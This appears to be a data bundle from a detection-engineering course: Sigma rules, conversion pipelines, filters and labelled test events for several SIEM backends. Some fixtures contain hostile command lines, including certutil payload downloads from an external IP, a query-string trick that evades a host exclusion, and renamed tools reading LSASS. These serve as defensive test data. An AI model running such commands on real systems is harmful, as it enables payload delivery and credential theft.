  service: google_workspace.admin
detection:
  selection:
    eventService: admin.googleapis.com
    eventName:
      - GRANT_DELEGATED_ADMIN_PRIVILEGES
      - GRANT_ADMIN_PRIVILEGE
      - ASSIGN_ROLE
  condition: selection
level: high
`,pipelines:[{yaml:`name: Google Workspace admin in Elastic
priority: 100
transformations:
  - id: drop_event_service
    type: drop_detection_item
    field_name_conditions:
      - type: include_fields
        fields:
          - eventService
  - id: gws_ecs
    type: field_name_mapping
    mapping:
      eventName: event.action
      role_name: google_workspace.admin.role.name
      actor.email: source.user.email
      ipAddress: source.ip
postprocessing:
  - id: gws_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-google_workspace.admin-*'
`,target:`esql`}],filters:[`title: Help desk roles assigned by the provisioning account
logsource:
  product: gcp
  service: google_workspace.admin
filter:
  rules:
    - 3f6f0f5e-8c1d-4b8e-9a43-2d6b7c0e5a11 # Google Workspace admin role granted
  provisioning:
    actor.email: svc-provisioning@example.com
  super_admin:
    role_name: _SEED_ADMIN_ROLE
  condition: not (provisioning and not super_admin)
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A phished admin makes a second account super admin", "eventService": "admin.googleapis.com", "eventName": "ASSIGN_ROLE", "role_name": "_SEED_ADMIN_ROLE", "actor": {"email": "it-admin@example.com"}, "ipAddress": "203.0.113.24"},
  {"_expect": false, "_note": "The provisioning account gives a new help desk hire the User Management Admin role", "eventService": "admin.googleapis.com", "eventName": "ASSIGN_ROLE", "role_name": "_USER_MANAGEMENT_ADMIN_ROLE", "actor": {"email": "svc-provisioning@example.com"}, "ipAddress": "198.51.100.7"},
  {"_expect": true, "_note": "Someone uses the provisioning account to create a super admin", "eventService": "admin.googleapis.com", "eventName": "ASSIGN_ROLE", "role_name": "_SEED_ADMIN_ROLE", "actor": {"email": "svc-provisioning@example.com"}, "ipAddress": "203.0.113.24"},
  {"_expect": false, "_note": "An admin renames a group", "eventService": "admin.googleapis.com", "eventName": "CHANGE_GROUP_NAME", "actor": {"email": "jane.doe@example.com"}, "ipAddress": "198.51.100.10"}
]
`}],splunk:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`windows-data-in-splunk`,text:`Windows data in Splunk`},title:`Failed network logons`,rule:`title: Failed network logons
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType: 3
  condition: selection
`,pipelines:[],filters:[],targets:[`splunk@splunk_windows`,`splunk@windows-audit`,`splunk`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`pick-the-pipeline`,text:`Pick the pipeline`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[],filters:[],targets:[`splunk`,`splunk@sysmon`,`splunk@windows-audit`,`splunk@splunk_cim`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[`splunk@splunk_cim`],section:{id:`fields-outside-the-data-model`,text:`Fields outside the data model`},title:`Renamed certutil downloads a file`,rule:`title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`splunk@splunk_cim`],events:`[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`search-by-index-time`,text:`Search by index time`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[{yaml:`name: Splunk index-time window
priority: 100
allowed_backends:
  - splunk
vars:
  earliest: -24h
  index_earliest: -15m@m
  index_latest: '@m'
postprocessing:
  - id: splunk_index_time
    type: simple_template
    template: |-
      earliest={pipeline.vars[earliest]} _index_earliest={pipeline.vars[index_earliest]} _index_latest={pipeline.vars[index_latest]} {query}
      | eval index_lag_seconds=_indextime-_time
      | sort 0 - _indextime
`}],filters:[],targets:[`splunk`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`one-macro-per-log-source`,text:`One macro per log source`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[{yaml:`name: Sigma log source macros
priority: 100
allowed_backends:
  - splunk
postprocessing:
  - id: logsource_macro
    type: template
    template: |-
      \`sigma_{{ rule.logsource.category or rule.logsource.service }}\` {{ query }}
`}],filters:[],targets:[`splunk@sysmon`,`splunk`]}],sqlite:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`the-table-comes-first`,text:`The table comes first`},title:`Enumerate All Information With Whoami.EXE`,rule:`title: Enumerate All Information With Whoami.EXE
logsource:
  category: process_creation
  product: windows
detection:
  selection_main_img:
    - Image|endswith: '\\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_main_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_main_*
level: medium
`,pipelines:[{yaml:`name: hunt.db tables
priority: 100
transformations:
  - id: process_creation_table
    type: set_state
    key: table
    val: process_creation
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
`}],filters:[],targets:[`sqlite`],events:`[
  {"Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /all", "User": "CONTOSO\\\\m.okafor", "_expect": true, "_note": "Attacker on the jump host"},
  {"Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami  /all", "User": "CONTOSO\\\\a.patel-adm", "_expect": true, "_note": "Admin checking a token, a true match you still have to triage"},
  {"Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami", "_expect": false, "_note": "Plain whoami is not the rule's concern"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`spray-as-a-correlation-rule`,text:`Spray as a correlation rule`},title:`Failed logon`,rule:`title: Failed logon
name: failed_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  condition: selection
---
title: Password spray from one source
correlation:
  type: value_count
  rules:
    - failed_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    field: TargetUserName
    gte: 10
level: high
`,pipelines:[{yaml:`name: hunt.db security table
priority: 100
transformations:
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
`}],filters:[],targets:[`sqlite`],replay:`[
  {"note": "One address tries ten accounts in five minutes", "alert": true, "every": "30s", "events": [
    {"_times": 10, "EventID": 4625, "LogonType": 3, "TargetUserName": "user{n}", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "One address tries the same account ten times", "alert": false, "every": "30s", "events": [
    {"_times": 10, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]}
]
`}],resilience:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`the-control-turned-off`,text:`The control turned off`},title:`Windows Vulnerable Driver Blocklist Disabled`,rule:`title: Windows Vulnerable Driver Blocklist Disabled
id: d526c60a-e236-4011-b165-831ffa52ab70
status: experimental
logsource:
  product: windows
  category: registry_set
detection:
  selection:
    TargetObject|endswith: '\\Control\\CI\\Config\\VulnerableDriverBlocklistEnable'
    Details: 'DWORD (0x00000000)'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns the blocklist off before loading a driver after the next reboot", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Control\\\\CI\\\\Config\\\\VulnerableDriverBlocklistEnable", "Details": "DWORD (0x00000000)", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe"},
  {"_expect": false, "_note": "A build script turns the blocklist on", "TargetObject": "HKLM\\\\System\\\\CurrentControlSet\\\\Control\\\\CI\\\\Config\\\\VulnerableDriverBlocklistEnable", "Details": "DWORD (0x00000001)", "Image": "C:\\\\Windows\\\\System32\\\\reg.exe"}
]
`}],baselining:[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`approving-by-process-name`,text:`Approving by process name`},title:`Rundll32 without arguments`,rule:`title: Rundll32 without arguments
id: 9c2f4e1a-5b7d-4c3e-8a6f-2d1b0e9c7a53
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\rundll32.exe'
    - OriginalFileName: 'RUNDLL32.EXE'
  selection_cli:
    CommandLine|endswith:
      - 'rundll32.exe'
      - 'rundll32.exe"'
      - 'rundll32'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Baseline for rundll32 without arguments
author: Contoso detection team
date: 2026-12-18
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9c2f4e1a-5b7d-4c3e-8a6f-2d1b0e9c7a53 # Rundll32 without arguments
  selection:
    ParentImage|endswith: '\\updater.exe'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "dropper named updater", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\updater.exe", "User": "CONTOSO\\\\alice"},
  {"_expect": false, "_note": "approved updater", "Image": "C:\\\\Windows\\\\SysWOW64\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "\\"C:\\\\Windows\\\\SysWOW64\\\\rundll32.exe\\"", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Updater\\\\updater.exe", "User": "NT AUTHORITY\\\\SYSTEM"},
  {"_expect": false, "_note": "normal use", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "User": "CONTOSO\\\\alice"},
  {"_expect": true, "_note": "ProgramData copy", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\ProgramData\\\\Contoso\\\\Updater\\\\updater.exe", "User": "NT AUTHORITY\\\\SYSTEM"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`approving-by-path-and-account`,text:`Approving by path and account`},title:`Rundll32 without arguments`,rule:`title: Rundll32 without arguments
id: 9c2f4e1a-5b7d-4c3e-8a6f-2d1b0e9c7a53
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\rundll32.exe'
    - OriginalFileName: 'RUNDLL32.EXE'
  selection_cli:
    CommandLine|endswith:
      - 'rundll32.exe'
      - 'rundll32.exe"'
      - 'rundll32'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[`title: Baseline for rundll32 without arguments
author: Contoso detection team
date: 2026-12-18
# review-by: 2027-06-18, or at the next golden image release
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 9c2f4e1a-5b7d-4c3e-8a6f-2d1b0e9c7a53 # Rundll32 without arguments
  selection:
    ParentImage: 'C:\\Program Files\\Contoso\\Updater\\updater.exe'
    User: 'NT AUTHORITY\\SYSTEM'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@microsoft_xdr`,`secops@secops_udm`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "dropper named updater", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\Users\\\\Public\\\\updater.exe", "User": "CONTOSO\\\\alice"},
  {"_expect": false, "_note": "approved updater", "Image": "C:\\\\Windows\\\\SysWOW64\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "\\"C:\\\\Windows\\\\SysWOW64\\\\rundll32.exe\\"", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Updater\\\\updater.exe", "User": "NT AUTHORITY\\\\SYSTEM"},
  {"_expect": false, "_note": "normal use", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "User": "CONTOSO\\\\alice"},
  {"_expect": true, "_note": "ProgramData copy", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "OriginalFileName": "RUNDLL32.EXE", "CommandLine": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "ParentImage": "C:\\\\ProgramData\\\\Contoso\\\\Updater\\\\updater.exe", "User": "NT AUTHORITY\\\\SYSTEM"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`scoring-anomalies-in-python`,text:`Scoring anomalies in Python`},title:`Machine-tempo command session`,rule:`title: Machine-tempo command session
name: machine_tempo_session
logsource:
  product: anomaly
  service: isolation_forest
detection:
  selection:
    anomaly_score|lt: -0.7
    median_gap_s|lt: 1
  condition: selection
level: low
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "agent session", "host": "srv01.contoso.com", "anomaly_score": -0.828, "median_gap_s": 0.49, "command_count": 41},
  {"_expect": false, "_note": "rare but slow", "host": "ws38.contoso.com", "anomaly_score": -0.625, "median_gap_s": 300.0, "command_count": 1},
  {"_expect": false, "_note": "fast but common", "host": "ws12.contoso.com", "anomaly_score": -0.41, "median_gap_s": 0.8, "command_count": 3},
  {"_expect": false, "_note": "ordinary session", "host": "ws05.contoso.com", "anomaly_score": -0.44, "median_gap_s": 14.2, "command_count": 12}
]
`}],secops:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`converting-to-udm`,text:`Converting to UDM`},title:`Whoami all`,rule:`title: Whoami all
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`secops@secops_udm`,`secops`],events:`[
  {"_expect": true, "_note": "An intruder enumerates its token after landing", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "A copy renamed to svc.exe still carries its original name", "Image": "C:\\\\Users\\\\Public\\\\svc.exe", "OriginalFileName": "whoami.exe", "CommandLine": "svc.exe -all"},
  {"_expect": false, "_note": "A helpdesk technician checks a laptop's network settings", "Image": "C:\\\\Windows\\\\System32\\\\ipconfig.exe", "OriginalFileName": "ipconfig.exe", "CommandLine": "ipconfig /all"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`filters-in-the-udm-query`,text:`Filters in the UDM query`},title:`Whoami all outside the inventory agent`,rule:`title: Whoami all outside the inventory agent
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\whoami.exe'
    CommandLine|contains|windash: ' -all'
  filter_main_inventory:
    ParentImage: 'C:\\Program Files\\Contoso Inventory\\agent.exe'
    User: 'svc_inventory'
  condition: selection and not filter_main_inventory
level: medium
`,pipelines:[],filters:[],targets:[`secops@secops_udm`],events:`[
  {"_expect": true, "_note": "An intruder lists the privileges of the account they took over", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "alice"},
  {"_expect": false, "_note": "The inventory agent, under its own account", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami /all", "ParentImage": "C:\\\\Program Files\\\\Contoso Inventory\\\\agent.exe", "User": "svc_inventory"},
  {"_expect": true, "_note": "The agent's path under another account", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "CommandLine": "whoami -all", "ParentImage": "C:\\\\Program Files\\\\Contoso Inventory\\\\agent.exe", "User": "alice"}
]
`}],scoring:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`scoring-each-alert`,text:`Scoring each alert`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
precision: 0.4
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: medium
tags:
  - attack.t1105
  - attack.command-and-control
`,pipelines:[{yaml:`name: Risk score and route
priority: 100
vars:
  precision: 0.1
  severity: {informational: 10, low: 25, medium: 50, high: 75, critical: 100}
postprocessing:
  - id: risk_score
    type: template
    template: |-
      {%- set sev = pipeline.vars.severity[rule.level.name | lower] -%}
      {%- set prec = rule.custom_attributes.get("precision", pipeline.vars.precision) -%}
      {%- set hunt = "detection.threat-hunting" in rule.tags | map("string") | list -%}
      {{ query }}
      | lookup asset_criticality host AS Computer OUTPUT criticality
      | eval risk_score={{ sev * prec }}*coalesce(criticality, 2)
      {% if hunt -%}
      | eval route="hunt"
      {%- elif rule.level.name == "INFORMATIONAL" -%}
      | eval route="risk"
      {%- else -%}
      | eval route=case(risk_score>=60, "page", risk_score>=30, "ticket", risk_score>=5, "risk", true(), "drop")
      {%- endif %}
`,target:`splunk`}],filters:[],targets:[`splunk`],events:`[
  {"_expect": true, "_note": "download", "Computer": "dc01.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "certificate check", "Computer": "ws12.contoso.com", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -verify cert.cer"}
]
`}],sentinel:[{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`the-missing-column`,text:`The missing column`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[{yaml:`name: ASIM original file name
priority: 5
transformations:
  - id: asim_original_file_name
    type: field_name_mapping
    mapping:
      OriginalFileName: TargetProcessFileOriginalName
`,target:`kusto@sentinel_asim`}],filters:[],targets:[`kusto@sentinel_asim`],events:`[
  {"_expect": true, "_note": "An attacker downloads a payload from an external IP with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads the same payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "A user verifies a certificate file with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -verify cert.cer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`known-limits`,text:`Known limits`},title:`Outbound to a watched range`,rule:`title: Outbound to a watched range
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Initiated: 'true'
    DestinationIp|cidr:
      - '203.0.113.0/24'
      - '2001:db8::/32'
    DestinationPort: 443
  condition: selection
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`kusto@sentinel_asim`,`kusto@azure_monitor`],events:`[
  {"_expect": true, "_note": "A host opens an outbound HTTPS connection to an IPv4 address", "Initiated": "true", "DestinationIp": "203.0.113.25", "DestinationPort": 443},
  {"_expect": true, "_note": "A host opens an outbound HTTPS connection to an IPv6 address", "Initiated": "true", "DestinationIp": "2001:db8::25", "DestinationPort": 443},
  {"_expect": false, "_note": "A remote client connects inbound to this host on port 443", "Initiated": "false", "DestinationIp": "203.0.113.25", "DestinationPort": 443}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`filters-or-watchlists`,text:`Filters or watchlists`},title:`Certutil download from cmd`,rule:`title: Certutil download from cmd
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  parent:
    ParentImage|endswith: '\\cmd.exe'
  condition: img and cli and parent
`,pipelines:[{yaml:`name: Watchlist allowlist
priority: 100
postprocessing:
  - id: watchlist_allowlist
    type: simple_template
    template: |-
      {query}
      | where Computer !in (_GetWatchlist('CertutilAllowedHosts') | project SearchKey)
`}],filters:[],targets:[`kusto@azure_monitor`],events:`[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "A user verifies a certificate file with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -verify cert.cer", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`narrow-exclusions`,text:`Narrow exclusions`},title:`Certutil download`,rule:`title: Certutil download
id: 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[],filters:[`title: Build agent CRL downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
  selection:
    ParentImage: 'C:\\BuildAgent\\bin\\Agent.Worker.exe'
    CommandLine|contains: ' http://pki.contoso.com/'
  condition: not selection
`],targets:[`kusto@azure_monitor`,`kusto@microsoft_xdr`,`kusto@sentinel_asim`],events:`[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload from an external IP", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "The build agent fetches a certificate revocation list from the internal PKI", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://pki.contoso.com/crl/root.crl root.crl", "ParentImage": "C:\\\\BuildAgent\\\\bin\\\\Agent.Worker.exe"},
  {"_expect": true, "_note": "An attacker hides the PKI hostname in the query string of a download", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe?x=pki.contoso.com a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
`}],"executable-identity":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`an-exclusion-by-name`,text:`An exclusion by name`},title:`LSASS opened for memory read`,rule:`title: LSASS opened for memory read
logsource:
  product: windows
  category: process_access
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess: '0x1010'
  filter_main_edr:
    SourceImage|endswith: '\\contoso-sensor.exe'
  condition: selection and not 1 of filter_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Mimikatz renamed to contoso-sensor.exe and run from Public reads LSASS", "SourceImage": "C:\\\\Users\\\\Public\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": true, "_note": "An unknown wuauhelper.exe in Public reads LSASS", "SourceImage": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": false, "_note": "The Contoso EDR sensor reads LSASS from its install folder", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\EDR\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`excluding-by-full-path`,text:`Excluding by full path`},title:`LSASS opened for memory read`,rule:`title: LSASS opened for memory read
logsource:
  product: windows
  category: process_access
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess: '0x1010'
  filter_main_edr:
    SourceImage: 'C:\\Program Files\\Contoso\\EDR\\contoso-sensor.exe'
  condition: selection and not 1 of filter_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Mimikatz renamed to contoso-sensor.exe and run from Public reads LSASS", "SourceImage": "C:\\\\Users\\\\Public\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": true, "_note": "An unknown wuauhelper.exe in Public reads LSASS", "SourceImage": "C:\\\\Users\\\\Public\\\\wuauhelper.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": false, "_note": "The Contoso EDR sensor reads LSASS from its install folder", "SourceImage": "C:\\\\Program Files\\\\Contoso\\\\EDR\\\\contoso-sensor.exe", "TargetImage": "C:\\\\Windows\\\\system32\\\\lsass.exe", "GrantedAccess": "0x1010"}
]
`}],"deeper/hallucinations":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`logons-for-made-up-accounts`,text:`Logons for made-up accounts`},title:`Logon for a non-existent account`,rule:`title: Logon for a non-existent account
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4776
    Status: '0xc0000064'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`esql@ecs_windows`],events:`[
  {"_expect": true, "_note": "guessed default admin", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "administrator2", "Workstation": "WS-0417"},
  {"_expect": true, "_note": "guessed service account", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "svc_sql", "Workstation": "WS-0417"},
  {"_expect": true, "_note": "Linux habit on Windows", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "root", "Workstation": "WS-0417"},
  {"_expect": false, "_note": "user typo", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "jsmtih", "Workstation": "WS-0233"},
  {"_expect": false, "_note": "deleted account in an old scheduled task", "EventID": 4776, "Status": "0xc0000064", "TargetUserName": "svc-backup", "Workstation": "APP-02"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`guessed-names-minus-your-convention`,text:`Guessed names, minus your convention`},title:`Logon for a guessed account name`,rule:`title: Logon for a guessed account name
id: ef94c902-2110-40a8-907b-f6a563c7b151
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4776
    Status: '0xc0000064'
  guessed:
    - TargetUserName|startswith:
        - 'admin'
        - 'svc'
        - 'sql'
        - 'backup'
    - TargetUserName:
        - 'root'
        - 'sa'
        - 'postgres'
        - 'oracle'
        - 'test'
  condition: selection and guessed
level: high
`,pipelines:[],filters:[`title: Contoso account naming convention
logsource:
  product: windows
  service: security
filter:
  rules:
    - ef94c902-2110-40a8-907b-f6a563c7b151 # Logon for a guessed account name
  convention:
    TargetUserName|startswith:
      - 'svc-'
      - 'adm-'
  computer:
